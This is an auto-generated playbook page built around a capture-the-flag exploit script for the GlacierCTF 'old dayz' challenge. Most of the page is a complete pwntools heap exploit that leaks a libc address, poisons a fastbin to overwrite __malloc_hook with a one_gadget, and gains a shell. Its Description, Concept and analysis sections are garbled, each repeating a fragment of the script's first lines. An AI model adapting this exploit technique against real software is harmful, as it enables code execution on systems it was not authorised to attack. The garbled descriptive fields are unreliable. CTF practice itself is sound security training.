# old dayz

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A56F15E3EAEBB93D`
> Repository: Adamkadaban/CTFs
> Original path: 1.CTFs/GlacierCTF/old_dayz/exploit.py
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/GlacierCTF/old_dayz/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 1.CTFs
**Difficulty:** 

## Description

!/bin/python3 p = remote("pwn.glacierctf.com", 13377)

## Concept

!/bin/python3 p = remote("pwn.glacierctf.com", 13377)

## Objective

Use the documented old dayz script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- old dayz
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/bin/python3 p = remote("pwn.glacierctf.com", 13377)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: old dayz

Run the documented old dayz script with challenge-specific values.

```python
#!/bin/python3

from pwn import *

e = ELF("./old")
l = ELF("./libc-2.23.so")

p = process(e.path, env={'LD_PRELOAD':l.path})
# p = remote("pwn.glacierctf.com", 13377)

def add(idx, size):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"idx:", str(idx))
    p.sendlineafter(b"size:", str(size))
    return idx

def delete(idx):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"idx:", str(idx))

def write(idx, contents):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"idx:", str(idx))
    p.sendlineafter(b"contents: ", contents)

def view(idx):
    p.sendlineafter(b"> ", b"4")
    p.sendlineafter(b"idx:", str(idx))

big = add(0, 1056)
a = add(1, 0x68)

delete(big)
view(big)

# leak
p.recvuntil(b"data: ")
leak = u64(p.recvuntil(b"\x7f").ljust(8, b"\x00"))
log.info("leak @ [0x%x]" % leak)
l.address = leak - 0x3c4b78
log.info("libc @ [0x%x]" % l.address)

# exploit
delete(a)

write(a, p64(l.sym.__malloc_hook - 35))
_ = add(2, 0x68)
mhook = add(3, 0x68)
write(mhook, b"a"*19 + p64(l.address + 0x4527a))
_ = add(5, 10)
p.sendline(b"cat f*")
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `1.CTFs/GlacierCTF/old_dayz/exploit.py`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/GlacierCTF/old_dayz/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
